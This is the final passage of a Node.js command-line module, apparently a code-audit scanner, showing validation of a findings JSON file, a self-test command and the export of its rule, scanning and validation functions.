        console.error(`Unknown option for validate: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      } else if (!findingsPath) {
        findingsPath = arg;
      } else {
        console.error(`Unexpected extra argument for validate: ${sanitizeOutputPath(arg)}`);
        printUsage();
        process.exit(1);
      }
    }
    if (!findingsPath) {
      printUsage();
      process.exit(1);
    }
    const targetFile = path.resolve(findingsPath);
    let raw;
    try {
      const st = fs.statSync(targetFile);
      if (!st.isFile() || st.size > MAX_FILE_BYTES) {
        throw new Error(`Findings file must be a regular file <= ${MAX_FILE_BYTES} bytes`);
      }
      raw = JSON.parse(fs.readFileSync(targetFile, 'utf8').replace(/^\uFEFF/, ''));
    } catch (err) {
      console.error(JSON.stringify({ valid: false, errors: [`Failed to read/parse JSON: ${sanitizeOutputPath(err.message)}`] }, null, 2));
      process.exit(1);
    }
    const result = validateFindings(raw, { rootDir, requireRoot, requireSnippet });
    console.log(JSON.stringify(result, null, 2));
    if (!result.valid) process.exitCode = 1;
  } else if (command === 'self-test') {
    runSelfTest();
  } else {
    printUsage();
    process.exit(1);
  }
}

const SHARED_CONTRACT = {
  MAX_FILE_BYTES,
  MAX_LINE_LENGTH,
  DEFAULT_MAX_FILES,
  MIN_TRACE_LINK_CHARS,
  MIN_CODE_SNIPPET_CHARS,
  MAX_COVERAGE_LIST,
  QUIET_IGNORE_DIRS: [...QUIET_IGNORE_DIRS].sort(),
  BINARY_CREDENTIAL_EXTS: [...BINARY_CREDENTIAL_EXTS].sort(),
  TRACE_LINKS: [...TRACE_LINKS],
  COVERAGE_NOTE,
  UNSCANNED_LANGUAGE_EXTS,
};

module.exports = {
  buildInventory,
  scanRedFlags,
  validateFindings,
  computeRecommendedResources,
  isValidDataRule,
  isTestOrFixturePath,
  isNonProdStackPath,
  compactEntryPoints,
  stripInlineComment,
  maskMultilineBlockComments,
  maskDiagnosticMessageStrings,
  maskDiagnosticLines,
  sanitizeOutputPath,
  selectPrioritizedRedFlags,
  checkTraceQuality,
  SHARED_CONTRACT,
  ENTRY_POINT_PATTERNS,
  RED_FLAG_RULES,
};

if (require.main === module) {
  main();
}
